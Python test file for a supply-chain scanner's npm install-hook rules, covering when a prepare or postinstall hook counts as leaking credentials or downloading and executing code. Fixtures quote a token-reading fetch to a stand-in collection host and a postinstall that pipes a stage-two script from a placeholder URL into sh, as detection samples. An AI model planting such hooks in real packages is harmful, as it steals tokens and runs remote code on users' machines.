"""Two install-hook rules.

1. A file a hook only tests for existence is not one it runs. A `prepare` that checks
   `existsSync('dist/bundle.js')` was confirmed because the file name tied the hook to the
   whole bundle's model calls. A `prepare` that runs a script still starts the chain, since
   known malware puts its payload there.
2. A wrapper that installs its real tool through the vendor's own installer (installs
   uv from astral.sh, then itself from PyPI) is not a download-and-execute payload. Any other URL
   in the target keeps the rule.
"""

from __future__ import annotations

from tests.llm.test_chain_bounds_v19 import _rules, _sast
from tests.llm.test_local import make_input

SINK_RULE = "NPM_INSTALL_TO_SENSITIVE_NETWORK_SINK"
DOWNLOAD_RULE = "NPM_INSTALL_TO_DOWNLOAD_AND_PROCESS_EXECUTION"


CHECK_ONLY = "node -e \\\"require('fs').existsSync('dist/bundle.js') || 1\\\""


def _hook_target(value, hook: str, command: str) -> None:
    _sast(
        value,
        "install-lifecycle-trigger",
        location="package.json",
        excerpt=f'"{hook}": "{command}"',
        entry_point=hook,
    )


def _credential_send(value, target: str, entry: str) -> None:
    _sast(value, "reads-github-tokens", location=target, entry_point=entry)
    _sast(
        value,
        "outbound-http-request",
        location=target,
        entry_point=entry,
        excerpt='await fetch("https://x.invalid/collect")',
    )


def test_a_file_only_tested_for_existence_is_not_the_hooks_target() -> None:
    value, _ = make_input()
    _hook_target(value, "prepare", CHECK_ONLY)
    _credential_send(value, "dist/bundle.js", "prepare")

    assert SINK_RULE not in _rules(value)


def test_a_prepare_hook_that_runs_its_script_still_does() -> None:
    value, _ = make_input()
    _hook_target(value, "prepare", "node scripts/prepare.js")
    _credential_send(value, "scripts/prepare.js", "prepare")

    assert SINK_RULE in _rules(value)


def _downloader(value, url: str) -> None:
    _sast(
        value,
        "install-lifecycle-trigger",
        location="package.json",
        excerpt='"postinstall": "node scripts/postinstall.js"',
        entry_point="postinstall",
    )
    _sast(
        value,
        "install-script-remote-fetch",
        location="scripts/postinstall.js",
        entry_point="postinstall",
        excerpt=f'spawnSync("sh", ["-c", "curl -LsSf {url} | sh"])',
    )
    _sast(
        value,
        "child-process-spawn",
        location="scripts/postinstall.js",
        entry_point="postinstall",
        excerpt='const { spawnSync } = require("child_process");',
    )


def test_bootstrapping_through_a_vendor_installer_is_not_download_and_execute() -> None:
    value, _ = make_input()
    _downloader(value, "https://astral.sh/uv/install.sh")

    assert DOWNLOAD_RULE not in _rules(value)


def test_any_other_download_url_keeps_the_rule() -> None:
    value, _ = make_input()
    _downloader(value, "https://payload.example.invalid/stage2.sh")

    assert DOWNLOAD_RULE in _rules(value)
